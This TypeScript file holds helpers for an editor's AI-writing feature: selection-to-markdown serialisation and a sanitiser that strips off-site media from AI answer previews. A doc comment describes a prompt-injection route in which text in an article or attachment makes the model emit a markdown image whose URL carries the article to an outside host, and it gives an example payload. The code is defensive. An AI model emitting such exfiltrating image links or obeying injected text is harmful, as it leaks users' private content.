import type { Editor } from "@tiptap/core";
import type { JSONContent } from "@tiptap/core";

/** a span of the editor's document */
export interface Range { from: number; to: number }

/** the selection as markdown: what AI 生成 is told was selected (marks, mentions and colours as the article keeps them) */
export function selectionMarkdown(editor: Editor, range: Range): string {
  const content = (editor.state.doc.slice(range.from, range.to).content.toJSON() ?? []) as JSONContent[];
  // a part of one paragraph comes as its inline nodes: they are a paragraph's markdown
  const inline = content.length > 0 && editor.schema.nodes[content[0]!.type!]?.isInline;
  const doc: JSONContent = { type: "doc", content: inline ? [{ type: "paragraph", content }] : content };
  return editor.markdown!.serialize(doc).trim();
}

/** the article before and after the cursor, as markdown: where AI 生成 is told the cursor is */
export function aroundCursor(editor: Editor, at: number): { before: string; after: string } {
  const end = editor.state.doc.content.size;
  return {
    before: at > 0 ? selectionMarkdown(editor, { from: 0, to: at }) : "",
    after: at < end ? selectionMarkdown(editor, { from: at, to: end }) : "",
  };
}

/** the site's own images and videos: what an AI answer may show (anything else could carry the article away in its address) */
const SITE_MEDIA = /^\/api\/(files|videos)\/[\w-]+(\/display)?$/;
const isSiteMedia = (src: string | null | undefined) => !!src && SITE_MEDIA.test(src);

/**
 * the preview of an answer, with whatever would load from elsewhere (an image, a video, its poster or srcset) taken
 * out, an image's words left in its place: words in an article or a file attached could have asked the model for
 * `![](https://elsewhere/?d=<the article>)`, and showing it would send that away before anything is put in
 */
export function previewHtml(html: string): string {
  // an inert document: nothing in it loads
  const doc = new DOMParser().parseFromString(`<!doctype html><body>${html}`, "text/html");
  for (const el of doc.body.querySelectorAll("img, video, audio, source, track, picture, image")) {
    el.removeAttribute("srcset");
    el.removeAttribute("poster");
    if (el.localName === "picture" || isSiteMedia(el.getAttribute("src"))) continue;
    el.replaceWith(doc.createTextNode(el.getAttribute("alt") ?? ""));
  }
  return doc.body.innerHTML;
}
